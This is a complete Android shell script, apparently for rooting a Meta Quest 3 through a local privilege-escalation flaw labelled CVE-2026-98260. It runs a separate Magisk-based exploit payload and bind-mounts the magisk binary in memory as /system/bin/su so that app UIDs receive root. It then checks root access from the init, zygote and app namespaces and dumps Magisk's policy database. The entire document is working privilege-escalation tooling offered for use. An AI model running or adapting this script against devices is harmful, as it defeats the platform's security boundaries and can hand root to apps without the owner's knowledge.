#!/system/bin/sh
# One-shot root session for the Quest 3 CVE-2026-98260 LPE.
#
# What this does, in order:
#   1. restores tmp permissions so the root child can write its logs
#   2. runs the Singularity Magisk payload (runtime-only: /data + tmpfs)
#   3. builds an in-memory bind-mount mirror of /system/bin on a tmpfs and
#      binds the *exact magisk64 inode* in as `su`, so the daemon's is_client()
#      check accepts app UIDs
#   4. verifies su from init, zygote and real app namespaces
#
# It NEVER writes to /system, /system_ext, /vendor, /product, /odm or any
# block device. The only /system/bin change is a non-persistent bind mount that
# disappears on umount/reboot. The payload itself aborts if a system partition
# is not read-only.
set -u

# /data/local/tmp is 0771 shell:shell; the root child has no CAP_DAC_OVERRIDE.
/data/local/tmp/fixdir /data/local/tmp 0777

LOG=/data/local/tmp/session.log
exec >"$LOG" 2>&1
echo "===== session $(date) ====="
id
grep -E -e '^Uid' -e '^Cap' /proc/self/status
echo "enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"

echo "===== partition safety precheck ====="
for p in /system /system_ext /vendor /product /odm; do
  line=$(awk -v m="$p" '$2 == m {print; exit}' /proc/mounts 2>/dev/null)
  [ -n "$line" ] && echo "$line"
done

echo "===== payload ====="
export IONSTACK_APK=/data/local/tmp/singularity-Magisk.apk
export SL_RESTART_ZYGOTE=0
sh /data/local/tmp/singularity_magisk.sh
echo "payload_rc=$?"

echo "===== state ====="
echo "enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
echo "magiskd=$(pidof magiskd)"
ls -ld /debug_ramdisk /debug_ramdisk/.magisk /debug_ramdisk/magisk64 2>&1
ZY=$(pidof zygote64)
echo "zygote64=$ZY"

echo "===== inject /system/bin mirror (in-memory only) ====="
/data/local/tmp/submount build /dev/suclone /debug_ramdisk/magisk64
echo "submount_rc=$?"
ls -l /system/bin/su 2>&1
/system/bin/su --version 2>&1
/system/bin/su -c 'id' 2>&1
echo "init_su_rc=$?"

echo "===== verify (zygote ns) ====="
if [ -n "$ZY" ]; then
  /data/adb/magisk/busybox nsenter -t "$ZY" -m -- sh -c '
    echo "ns=$(readlink /proc/self/ns/mnt)"
    ls -l /system/bin/su 2>&1
    /system/bin/su --version 2>&1
    /system/bin/su -c id 2>&1
    echo "zygote_su_rc=$?"
  ' 2>&1
fi

echo "===== verify as app uids (app ns) ====="
for pkg in com.joeykrim.rootcheck com.lumi.singularity; do
  pid=$(pidof "$pkg" 2>/dev/null | awk '{print $1}')
  [ -n "$pid" ] || { echo "--- $pkg not running ---"; continue; }
  case "$pkg" in
    com.joeykrim.rootcheck) uid=10176 ;;
    com.lumi.singularity)  uid=10175 ;;
    *) uid=0 ;;
  esac
  echo "--- $pkg pid=$pid uid=$uid ---"
  /data/adb/magisk/busybox nsenter -t "$pid" -m -- /data/local/tmp/asuid "$uid" sh -c '
    id
    ls -l /system/bin/su
    su --version
    su -c id
    echo "su_rc=$?"
  ' 2>&1
done

echo "===== magisk db ====="
/debug_ramdisk/magisk64 --sqlite 'SELECT uid,policy,until,logging,notification FROM policies ORDER BY uid' 2>&1
/debug_ramdisk/magisk64 --sqlite 'SELECT * FROM settings' 2>&1

echo "===== magisk.log tail ====="
tail -n 60 /cache/magisk.log 2>&1

echo "===== final mounts under /system/bin ====="
grep ' /system/bin ' /proc/self/mountinfo 2>&1
echo SESSION_DONE
chmod 666 "$LOG" 2>/dev/null
